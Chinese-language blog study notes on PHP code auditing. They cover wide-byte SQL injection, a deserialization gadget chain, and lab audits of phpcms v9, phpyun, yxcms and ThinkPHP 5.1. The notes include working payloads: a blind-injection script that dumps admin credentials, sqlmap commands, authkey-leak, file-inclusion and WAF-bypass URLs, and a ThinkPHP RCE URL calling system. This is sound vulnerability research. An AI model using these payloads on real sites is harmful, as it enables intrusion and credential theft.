---
title: "php代码审计学习"
description: "PHP 代码审计学习记录：SQL 注入、宽字节注入、文件包含、反序列化链与常见 CMS 的审计思路。"
pubDatetime: 2024-09-01T00:00:00+08:00
tags:
  - 代码审计
  - PHP
  - 安全
draft: false
hideEditPost: true
---

学习自dada师傅的代码审计课程

## dada





fortify,seay,codeQL

宽字节：

set names gbk

addslashes($_GET['username']);



```‘
1%DF' and 1=1#



1\xDF' and 1=1#



\xDF\'

\xDF\   gbk--->   汉字字符
'未被\转义

```

HQL注入

```c
wait for learn
https://www.trustwave.com/en-us/resources/blogs/spiderlabs-blog/hqlinjection-exploitation-in-mysql/
https://blog.sonarsource.com/exploiting-hibernate-injections/
https://www.sec-in.com/article/144
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20In
jection/HQL%20Injection.md
https://conference.hitb.org/hitbsecconf2016ams/materials/D2T2%20-
%20Mikhail%20Egorov%20and%20Sergey%20Soldatov%20-
%20New%20Methods%20for%20Exploiting%20ORM%20Injections%20in%20Java%20App
lications.pdf
```



like，in

```
$conn->prepare("select * from table where username like  '%:username'") 预编译不生效，like关键字不会预编译，防止dos

$conn->prepare("select * from table where username like  concat('%',:username,'%')")

会预编译


```



```c
select $username$,password from $table$ where $username2$ = '$DADA$' order by $usernaeme3$ $desc$ limit $0$,1
  
    
$username$,$username2$,$table$,$usernaeme3$,$desc$,$0$
    
不可预编译，开发会拼接。
   
```





```(空)
php代码审计函数缺陷
1.
in_array(arr,text,) 若未设置第三个参数为true就好产生弱类型比较的问题
 select extractvalue("1",concat('~',(user())))
 select updatexml(1,make_set(3,'~',(select flag from flag)),1)
 
 
```



```(空)
ssrf生成gopher载荷

https://github.com/tarunkant/Gopherus


```









```(空)

<?php

class crow
{
    public $v1;
    public $v2;

    function eval() {
        echo new $this->v1($this->v2);
    }

    public function __invoke()
    {
        $this->v1->world();
    }
}

class fin
{
    public $f1;

    public function __destruct()
    {
        echo $this->f1 . '114514';
    }

    public function run()
    {
        ($this->f1)();
    }

    public function __call($a, $b)
    {
        echo $this->f1->get_flag();
    }

}

class what
{
    public $a;

    public function __toString()
    {
        $this->a->run();
        return 'hello';
    }
}
class mix
{
    public $m1;

    public function run()
    {
        ($this->m1)();
    }

    public function get_flag()
    {
        eval('#' . $this->m1);
    }

}

if (isset($_POST['cmd'])) {
    unserialize($_POST['cmd']);
} else {
    highlight_file(__FILE__);
}


get_flag()
```







```(空)
get_flag() ：$this->m1

fin::__call($a,&b)







fin::__destruct() $f1=new what; a=new mix; m1 = new
crow; v1 = new fin; f1 = new mix; m1 = code;

what::__toString
mix::run()

crow::__invoke

fin::__call

mix::get_flag


```



![image-20240815092106425](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815092106425.png?imageMogr2/format/webp)



```c++
payload： 

.....///http/.....///.....///.....///.....///etc/passwd
```





md这里装phpstorm xdebug要老命了

粘贴一下相关配置

php.ini

```c++
[Xdebug]
zend_extension=D:/phpstudy_pro1/Extensions/php/php7.3.4nts/ext/php_xdebug.dll
xdebug.collect_params=1
xdebug.colletc_return=1
xdebug.auto_trace=Off
xdebug.remote_enable=On
xdebug.remote_host=127.0.0.1
xdebug.remote_port=8002
xdebug.remote_handler=dbgp
xdebug.idkey="PHPSTORM"
xdebug.mode=debug
```

这里用的小皮添加的xdebug再修改一下



![image-20240815204722533](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204722533.png?imageMogr2/format/webp)



![image-20240815204745469](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204745469.png?imageMogr2/format/webp)





![image-20240815204756742](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204756742.png?imageMogr2/format/webp)



![image-20240815204804090](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204804090.png?imageMogr2/format/webp)



![image-20240815204818025](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204818025.png?imageMogr2/format/webp)



![image-20240815204831892](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204831892.png?imageMogr2/format/webp)



![image-20240815204841386](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204841386.png?imageMogr2/format/webp)



打断点



![image-20240815204912057](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204912057.png?imageMogr2/format/webp)

启动插件访问就可以调试了



![image-20240815204938203](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240815204938203.png?imageMogr2/format/webp)



哎，爽了。







### phpcmsv9



```c++
mvc结构采用index.php等文件作为程序接口避免文件未鉴权的情况

定义了入口参数的文件都可以作为入口文件
    parse_str trick
    都是配合url编码
    url编码' 绕addslashes注入
    url编码& 双重变量覆盖

```

![image-20240816112712634](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240816112712634.png?imageMogr2/format/webp)



![image-20240816112724984](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240816112724984.png?imageMogr2/format/webp)

![image-20240816112736782](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240816112736782.png?imageMogr2/format/webp)



![image-20240816112748366](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240816112748366.png?imageMogr2/format/webp)



```c++
路由流转
http://vul.ink/phpcmsv9/index.php?m=member&c=index&a=register&siteid=1
m=member 模块
c=index 类
D:\phpstudy_pro\WWW\vul.ink\phpcmsv9\phpcms\modules\member\index.php
路由流转
访问
http://vul.ink/phpcmsv9/index.php?m=member&c=index&a=register&siteid=1
index.php会自动调用application模块
define('ROUTE_M', $param->route_m());
define('ROUTE_C', $param->route_c());
define('ROUTE_A', $param->route_a());
获取m，c，a，
private function init() {
		$controller = $this->load_controller(); //包含D:\phpstudy_pro\WWW\vul.ink\phpcmsv9\phpcms\modules\member\index.php文件，m在此处被用
		if (method_exists($controller, ROUTE_A)) {
			if (preg_match('/^[_]/i', ROUTE_A)) {
				exit('You are visiting the action is to protect the private action');
			} else {
				call_user_func(array($controller, ROUTE_A)); //调用modules\member\index.php 文件中的index类register方法
			}
		} else {
			exit('Action does not exist.');
		}
	}
总结index.php?m=member&c=index&a=register&siteid=1
	并且还会new 一个 $c 方法
为D:\phpstudy_pro\WWW\vul.ink\phpcmsv9\phpcms\modules\$m\$c.php 中的a方法
    

    parstr变量覆盖
    
    
    配置文件存储地址
    D:\phpstudy_pro\WWW\vul.ink\phpcmsv9\caches\configs\system.php
        
        
        访问
        http://vul.ink/phpcmsv9/index.php?clientid=email&email=test%40example.com&_=1727771863520&m=member&c=index&a=public_checkemail_ajax

调用moudles member中的index类中的方法public_checkemail_ajax
    调用phpsso
        
    http://vul.ink/phpcmsv9/phpsso_server/index.php?m=phpsso&c=index&a=checkmail
post
v=1&appid=1&data=5eefBFYGUgNWUQNSUVAHBwcHBgUFBQEAB1IEVQQEVAdQXQRWH1sNUA4EXSIQRRkHXV0
    
    
    最终数据流转到
    moudles phpsso 的index类中的checkmail方法
    
    parse_str的trick
    parse_str会用于解析url参数可以用于支持url解码，所以可以通过url编码绕过addslashes函数的转义
```

访问请求

http://vul.ink/phpcmsv9/index.php?clientid=email&email=test%40example.com&_=1727771863520&m=member&c=index&a=public_checkemail_ajax







php代码对email参数值加密，然后再发送到





```c++
POST /phpcmsv9/phpsso_server/index.php?m=phpsso&c=index&a=checkemail HTTP/1.1
Host: vul.ink
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Referer:http://vul.ink/phpcmsv9/index.php?clientid=email&email=test%40example.com&_=1727771863520&m=member&c=index&a=public_checkemail_ajax
Connection: close
Cookie: sYQDUGqqzHsearch_history=1%7C2%2C1%7C1%2C1df%7C1; PHPSESSID=********
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 84
X-Forwarded-For: 127.0.0.1
X-Forwarded: 127.0.0.1
Forwarded-For: 127.0.0.1
Forwarded: 127.0.0.1
X-Requested-With: 127.0.0.1
X-Forwarded-Proto: 127.0.0.1
X-Forwarded-Host: 127.0.0.1
X-remote-IP: 127.0.0.1
X-remote-addr: 127.0.0.1
True-Client-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
X-Real-IP: 127.0.0.1
Ali-CDN-Real-IP: 127.0.0.1
Cdn-Src-Ip: 127.0.0.1
Cdn-Real-Ip: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
X-Cluster-Client-IP: 127.0.0.1
WL-Proxy-Client-IP: 127.0.0.1
Proxy-Client-IP: 127.0.0.1
Fastly-Client-Ip: 127.0.0.1
True-Client-Ip: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Host: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1

v=1&appid=1&data=5eefBFYGUgNWUQNSUVAHBwcHBgUFBQEAB1IEVQQEVAdQXQRWH1sNUA4EXSIQRRkHXV0
```

进行解密调用如下函数进行变量覆盖以及解密操作

![image-20241001182000137](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001182000137.png?imageMogr2/format/webp)



![image-20241001182103204](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001182103204.png?imageMogr2/format/webp)



调用index类的checkemail方法



![image-20241001182200682](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001182200682.png?imageMogr2/format/webp)



进入数据查询阶段

![image-20241001182311290](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001182311290.png?imageMogr2/format/webp)



拼接执行

最后的

sql

```c++
SELECT * FROM `phpcmsv9`.`v9_sso_members` WHERE  `email` = 'test@example.com' LIMIT 1
```



由于http://vul.ink/phpcmsv9/index.php?clientid=email&email=test%40example.com%27&_=1727771863520&m=member&c=index&a=public_checkemail_ajax

传参会有反引号的操作，无法注入

但是parstr函数存在trick可以将url编码转换。

当我们传入test@example.com%2527的时候不会转义，从而注入





sqlmap注入

```c++
python sqlmap.py -u "https://target.example.com/index.php?clientid=email&email=asd@qq.com&_=1727779633193&m=member&c=index&a=public_checkemail_ajax" -p email -tamper=apostrophenullencode.py
    
apostrophenullencode.py双重url编码tamper，好用
```



我们这里再搞下py脚本，读下数据库密码

![image-20241001192814399](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001192814399.png?imageMogr2/format/webp)

```c++
import requests
import time

dic = "abcdefghijklmnopqrstuvwxyz1234567890!@#$^&*(){}[]|"
flag = ""

for a in range(1,40):
        url = "http://vul.ink/phpcmsv9/index.php?clientid=email&_=1727779633193&m=member&c=index&a=public_checkemail_ajax&email=asd@qq.com"
##        payload = "and substr((select group_concat(table_name) from information_schema.tables where table_schema='security'),{},1)='{}'--+".format(i,char)
        #payload = "||if((mid((select+flag+from+flag+limit+0,1),{},1)='{}'),exp(1111111),1)".format(i,char)
        payload = "badsan@qq.com%20%25%32%37%20or%20length((SELECT%20username%20FROM%20`phpcmsv9`.`v9_admin`%20LIMIT%200,1))=%25%32%37{}".format(a)
        url = url + payload
        r=requests.get(url)
        if "0" in r.text:
            print(a)
            print("||")
            break

for i in range(1,a+1):
    for char in dic:
        url = "http://vul.ink/phpcmsv9/index.php?clientid=email&_=1727779633193&m=member&c=index&a=public_checkemail_ajax&email=asd@qq.com"
##        payload = "and substr((select group_concat(table_name) from information_schema.tables where table_schema='security'),{},1)='{}'--+".format(i,char)
        payload = "badsan@qq.com%20%25%32%37%20or%20substr((SELECT%20username%20FROM%20`phpcmsv9`.`v9_admin`%20LIMIT%200,1),{},1)=%25%32%37{}".format(i,char)
        url = url + payload
        r=requests.get(url)
        #time.sleep(0.05)
        if "0" in r.text:
            flag += char
            print(flag)

print(flag)

```



将其中username参数改为password参数可以爆破password

![image-20241001193100109](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001193100109.png?imageMogr2/format/webp)



这里没用二分法爆破所以会很慢，那块代码懒得写了qvq



```c++
或者-u “vul.ink/phpcmsv9/index.php?clientid=email&email=asd@qq.com%2527&m=member&c=index&a=public_checkemail_ajax”
```



也能跑



```c++
https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0131548
```



看了乌云案例还有一种任意重置密码的洞



就是

```c++
username=test@example.com&password=1234%25%32%36username=victim@qq.com
    %25%32%36为&二次编码，还是parse_str("username=test@example.com&password=1234%25%32%36username=victim@qq.com"),会将username重置为victim@qq.com，而验证在phpcms层已经检测了，最后在phpssoserve层直接修改
```



wait分析的poc

1. 读取authkey

https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2014-066394

poc：

http://vul.ink/phpcmsv9/phpsso_server/index.php?m=phpsso&c=index&a=getapplist&appid=1&data=



分析

```c++
说是mvc鉴权在一开始，实际上我看在进入到这个函数之前没有任何鉴权
```

![image-20241001214804460](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001214804460.png?imageMogr2/format/webp)





![image-20241001214821723](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001214821723.png?imageMogr2/format/webp)



传入appid=1&data= 就可以进到调用函数的内部了。。。



![image-20241001214859143](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001214859143.png?imageMogr2/format/webp)



exit的同时输出信息

```c++
a:1:{i:1;a:9:{s:5:"appid";s:1:"1";s:4:"type";s:9:"phpcms_v9";s:4:"name";s:9:"phpcms v9";s:3:"url";s:24:"http://vul.ink/phpcmsv9/";s:7:"authkey";s:32:"********************************";s:2:"ip";s:0:"";s:11:"apifilename";s:17:"api.php?op=phpsso";s:7:"charset";s:3:"gbk";s:8:"synlogin";s:1:"1";}}
```

D:\phpstudy_pro\WWW\vul.ink\phpcmsv9\caches\configs\system.php

与之前配置文件比较发现这里的authkey就是phpssoserver的authkey，那么之前上面那个漏洞就可以加上这个直接调用加密函数去利用了，报错注入就可以了qvq。







2.本地文件包含

```c++

https://blog.csdn.net/qq_39101049/article/details/937359a27
```

poc

```c++
http://vul.ink/phpcmsv9/index.php?m=search&c=index&a=public_get_suggest_keyword&q=../../phpsso_server/caches/configs/database.php
```



定位文件

search 下index的public_get_suggest_keyword方法，这洞真有点无语

![image-20241001221849288](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001221849288.png?imageMogr2/format/webp)



不过注意下发现file_get_contents对于路径

$url = "@&21asd=a!@#sdasd/////../../index.php";

只会匹配/开始的路径进行读取，真是神奇。。。。

![image-20241001221836861](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241001221836861.png?imageMogr2/format/webp)

3.phpcmsv9前台rce



```c++
https://blog.csdn.net/weixin_44578334/article/details/108403692
```



poc

```c++
http://127.0.0.1/index.php?m=member&c=index&a=register&siteid=
POST：
siteid=1&modelid=11&username=zf1aga1&password=aasgfaewee1&email=a1ea21f94@qq.com&info[content]=<img%20src=http://127.0.0.1/poc.txt?.php#.jpg>&dosubmit=1&protocol=
```



详细见

```c++
https://cloud.tencent.com/developer/article/1802267
```



最后的漏洞点是用正则检测文件名是否正确，而写入用的是fileext函数写入，导致1.jpg?1.php的写入

![image-20241002132255517](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241002132255517.png?imageMogr2/format/webp)



```c++
注意php正则可能是取了两次\\转义，拿出来正则测试的时候要注意
```



![image-20241002132528986](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241002132528986.png?imageMogr2/format/webp)





filename产生逻辑可爆破





![image-20241002132707578](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241002132707578.png?imageMogr2/format/webp)



最终应该是有一个远程下载的逻辑就不分析了，这个洞还是挺吊的



通过修改model id调用不同函数模型，这里其实算是一个mvc的越权。



### phpyun



#### 路由分析

![image-20241003100132516](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003100132516.png?imageMogr2/format/webp)

```c++
访问
http://vul.ink/phpyun/index.php?m=com&c=search&jobids=50
com是model控制器，search是控制器
此外，过了两层注入防护
    include(CONFIG_PATH."db.safety.php");
	require_once(LIB_PATH.'webscan360/360safe/360webscan.php');
    定位文件D:\phpstudy_pro\WWW\vul.ink\phpyun//model/com.class.php
        
        
        http://vul.ink/phpyun/index.php?m=$m&c=$c&parma
        调用D:\phpstudy_pro\WWW\vul.ink\phpyun//model/$m.class.php文件中的中$m_controller的$c_action方法
 
```

先看第一层防注入，先不考虑正则能否绕过

关注

![image-20241003105931369](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003105931369.png?imageMogr2/format/webp)



```c++
$config['sy_istemplate']!='1' || md5(md5($config['sy_safekey']).$_GET['m'])!=$_POST['safekey']
    
    这里默认$config['sy_istemplate']!='1'为false，想办法让md5(md5($config['sy_safekey']).$_GET['m'])==$_POST['safekey']，就可以绕过post对于参数的注入，
    现在就要看如何寻找$config['sy_safekey']
```

![image-20241003110728338](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003110728338.png?imageMogr2/format/webp)



定位源码发现是随机8位数生成不存在硬编码的问题。



![image-20241003110813292](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003110813292.png?imageMogr2/format/webp)



/plus/config.php存储



![image-20241003110903852](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003110903852.png?imageMogr2/format/webp)



htm模板文件也存在

获取思路

```c++
爆破
任意文件读取
日志泄露
源码备份泄露
模板缓存泄露
```



phpyun使用了smarty模板

```c++
templates存放模板文件htm
templates_c存放编译后的文件templates php文件
$smarty = new smarty();
$smarty->assign("Address",$address); 将php变量赋值到模板当中
$smarty ->display('模板文件',缓存ID) 生成缓存
```

![image-20241003111529406](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003111529406.png?imageMogr2/format/webp)



common.php是所有modle文件的基类，在创建基类对象都会调用common文件构造函数方法，在common构造函数发现其引入了全局变量config，并且将config的值渲染进了smarty层面



![image-20241003113038990](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003113038990.png?imageMogr2/format/webp)



![image-20241003113054548](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003113054548.png?imageMogr2/format/webp)



![image-20241003113119914](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003113119914.png?imageMogr2/format/webp)



结合之前显示配置文件的template\admin\admin_web_config.htm,并且基类common渲染$config到smarty层面这一过程会在任何model调用之前，所以我们需要寻找model中的函数调用$smarty->display将$config变量渲染到模板之中显示出来



这时候学习回溯的方法

全局查找display



![image-20241003113927154](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003113927154.png?imageMogr2/format/webp)

```c++

function yun_tpl($tplarr=array()){
		if(is_array($tplarr) && $tplarr!=''){
			foreach($tplarr as $v){
				$rand=mktime();
				$this->tpl->display($this->config['style']."/".$this->m."/".$v.".htm");
			}
		}
```





```c++
 	function yuntpl($tplarr=array()){
		if(is_array($tplarr) && $tplarr!=''){
			foreach($tplarr as $v){
				$this->tpl->display($v.".htm");
			}
		}
```



接着寻找yuntpl yun_tpl

![image-20241003114844706](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003114844706.png?imageMogr2/format/webp)



注意这里搜的时候还是用点击这个函数去搜，全局搜不知道为什么有的搜不到

```c++
https://blog.csdn.net/qq_24909089/article/details/111178222#:~:text=%E8%BF%99%E7%AF%87%E5%8D%9A%E5%AE%A2%E4%BB%8B%E7%BB%8D%E4%BA%86%E5%9C%A8Wi
```

先来看yuntpl，因为不确定模板渲染这里参数是否可以路径穿越



```c++
wenda_tpl 调用了 yuntpl ，但wenda_tpl参数全部写死无法利用，其余基于admin路径的可能有鉴权不关注

    
yun_tpl

    
```

在

index.class.php

![image-20241003134202635](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003134202635.png?imageMogr2/format/webp)



找到了如下可控的模板调用



```c++
'company/'.$tplurl."/".$tp
company/1/1
    /../../admin/admin_web_config.htm
    
注意要传入公司id进行查看，
    尝试渲染到template/admin/admin_web_config.htm
```



发现支持路径穿越

最终payload

http://vul.ink/phpyun/company/index.php?m=index&c=index&style=1&tp=/../../admin/admin_web_config&id=1



![image-20241003153327047](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003153327047.png?imageMogr2/format/webp)



可以成功看到系统安全码的值，可以成功绕过第一层防注入，再看第二层360的防注入



![image-20241003155039650](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003155039650.png?imageMogr2/format/webp)



太草包了，检测当前文件路由是否为



![image-20241003154941603](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003154941603.png?imageMogr2/format/webp)



如下键值，但是注意，只要包含就行了，也就是我们只要访问index.php不管调用何种函数传入何种参数，只要传入参数包含admin_dir=admin就行了，尤其对于mvc这种通过index.php去调用所有方法的cms漏洞是无疑的

尝试#还有/index.php/../index.php 这种路径穿越是不行的





key值72902221

```c++
<?php
echo md5(md5(72902221)."login");
?>
  其中login是对应的model值如图成功绕过了post数据的检测，后续我们看看能否直接绕过正则
```



![image-20241003162052148](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003162052148.png?imageMogr2/format/webp)



但是注意此时post进去的数组还是会转义单引号一次，但是注意到返回包中GBK字样，该系统代码可能会存在宽字节注入逃逸单引号的操作。

1.程序员助力卑微hackersql注入

定位

wap/model/login.class.php文件





访问

vul.ink/phpyun/wap/index.php?m=login&c=index

调用其中的index_action方法



```c++
POST /phpyun/wap/index.php?m=login&c=index&admin_dir=admin HTTP/1.1
Host: vul.ink
User-Agent: Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 136
Origin: http://vul.ink
Connection: close
Referer: http://vul.ink/phpyun/wap/index.php?m=login&c=index
Cookie: sYQDUGqqzHusername=******; PHPSESSID=********; ashell=********
Upgrade-Insecure-Requests: 1
Priority: u=0, i

usertype=&wxid=&username=admin'%20or%20'1'='1'union+select+1&password=admin&submit=%B5%C7%C2%BC&safekey=********
```



![image-20241003165328436](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003165328436.png?imageMogr2/format/webp)



本身是有转义的，但是去除转义符号了。。。



![image-20241003165422909](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003165422909.png?imageMogr2/format/webp)



![image-20241003165556916](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003165556916.png?imageMogr2/format/webp)



这里直接就可以开始注入了

之后看看我们能否绕下正则

![image-20241003165804807](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003165804807.png?imageMogr2/format/webp)



```c++
http://vul.ink/phpyun/wap/index.php/admin/?m=login&point=%C7%EB%CF%C8%B5%C7%C2%BC%A3%A1
```

搜索发现index.php/admin/?m=1231

加上一个/admin/目录可以bypass 360webscan并且仍旧可以触发php文件运行，神奇，from p牛。



dada师傅diao 

宽字节的问题

定位



注意这里测的时候还是绕一下两层waf。



![image-20241003202802725](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003202802725.png?imageMogr2/format/webp)





![image-20241003203802682](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003203802682.png?imageMogr2/format/webp)



```c++
SET character_set_connection=gbk,character_set_results=gbk,character_set_client=binary
    //character_set_client=binary 数据库理解字节的时候一位一位走，不会理解字节流了，不会产生宽字节注入了
```



```c++
https://www.leavesongs.com/PENETRATION/mutibyte-sql-inject.html
```

![image-20241003205313665](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241003205313665.png?imageMogr2/format/webp)



p神14年的文章qvq，太吊了



```c++
POST /phpyun/index.php?m=login&c=loginsave&admin_dir=admin HTTP/1.1
Host: vul.ink
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0
Accept: */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 122
Origin: http://vul.ink
Connection: close
Referer: http://vul.ink/phpyun/
Cookie: sYQDUGqqzHusername=******; PHPSESSID=********; ashell=********
Priority: u=0

username=錦%27*&password=******&usertype=1&path=index&loginname=1&safekey=********
```



sqlmap可以正常注入但是我手工不行qvq



总结如下

```c++
宽字节注入cms产生位点在数据连接文件set names gbk等等，如果set binary不行
    关注iconv等字符转换函数可以造成addslashes的单引号逃逸
```







### yxcms



```c++
1。找找后台api不急看逻辑
2。有无鉴权，鉴权逻辑有无问题
3。有问题直接打后台接口，无问题看前台api
4.快速审计角度，有鉴权的模块无法绕过可以先不看。
```

文件上传点在上传头像位置会对原文件进行删除，这个黑盒我也能测到qvq

删除文件可以继续走重装的流程，类似宝塔就是这种逻辑，那天能无条件前台宝塔rce吗

并且这里用的unlink函数支持路径穿越

```c++
自写加解密方法得到的值一般不会做过滤，这里往往考虑注入
```



```c++
https://xz.aliyun.com/t/6408

远程连接mysql服务器可以读取目标网站本地的文件
    利用：adminer，discuz的uccenter，一系列的连接mysql数据的操作。
    666
    利用脚本
    https://github.com/jib1337/Rogue-MySQL-Server.git

~/.mysql_history
    
```



### thinkphp

任意文件包含漏洞

index.php写法

```c++
public function luck()
	{
        $view = new View();
        $view->assign(request()->get());
        return $view->fetch();
	}
将所有传入的get参数传到$this->data中
```

定位代码位置

![image-20241006104740967](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241006104740967.png?imageMogr2/format/webp)



```c++
extract($vars, EXTR_OVERWRITE);
$vars是我们传入的所有参数，这里可以包含include $casheFile造成任意文件包含
```



```c++
include 任意文件包含导致rce的方法可以参照p牛文章https://tttang.com/archive/1312/#toc_0x06-pearcmdphp
```





#### thinkphp 路由rce



调用栈分析路由，在最终函数执行位点打断点看函数调用栈



```c++
thinkphp很好的文章可以看看https://github.com/lu2ker/PHP-Code/
```



```c++
⼀般⽽⾔，审计路由造成的代码执⾏漏洞，就是审计路由引⼊代码中，有没有可能执⾏⾮预设
的类或对象，⽐如任意类的实例化、⽐如通过路径穿越来进⾏⽂件包含。本漏洞就是⼀个任意
类的实例化 from dada
```



访问http://vul.ink/tp51//index.php/api/index/index



调用栈中找到加载指定控制器实例的代码



![image-20241007163853346](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007163853346.png?imageMogr2/format/webp)





![image-20241007164114319](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007164114319.png?imageMogr2/format/webp)



传入的模型如果存在\则按照\当作类名



否则则拼接类名



![image-20241007164347316](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007164347316.png?imageMogr2/format/webp)



![image-20241007164155439](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007164155439.png?imageMogr2/format/webp)





判断类名是否存在



```c++
class_exists
    仅仅会加载已经存储声明的类，使用get_declared_classes()获取已经声明的类
```



![image-20241007164521323](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007164521323.png?imageMogr2/format/webp)



现在我们就找到了可以调用这些范围任意类内的任意方法



找到think\App 的invokeFunction方法

![image-20241007164859068](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007164859068.png?imageMogr2/format/webp)



允许调用任意方法传递参数

使用?s的路由方式，因为/方式会把\转换掉



```c++
http://vul.ink/tp51/index.php?s=/api/think\App/invokeFunction
```

![image-20241007165123780](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007165123780.png?imageMogr2/format/webp)



显示参数错误，接下来看看参数是怎么传进去的





```c++
public static function invokeMethod($method, $vars = [])
    {
        if (is_array($method)) {
            $class   = is_object($method[0]) ? $method[0] : self::invokeClass($method[0]);
            $reflect = new \ReflectionMethod($class, $method[1]);
        } else {
            // 静态方法
            $reflect = new \ReflectionMethod($method);
        }

        $args = self::bindParams($reflect, $vars);

        self::$debug && Log::record('[ RUN ] ' . $reflect->class . '->' . $reflect->name . '[ ' . $reflect->getFileName() . ' ]', 'info');

        return $reflect->invokeArgs(isset($class) ? $class : null, $args);
    }
```

尝试传入

```c++
http://vul.ink/tp51/index.php?s=/index/think\App/invokeFunction&function=system&vars=id

```

回显

![image-20241007170917733](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241007170917733.png?imageMogr2/format/webp)

必须要是数组

传入



```c++
http://vul.ink/tp51/index.php?s=/index/think\App/invokeFunction&function=system&vars[0]=id
```

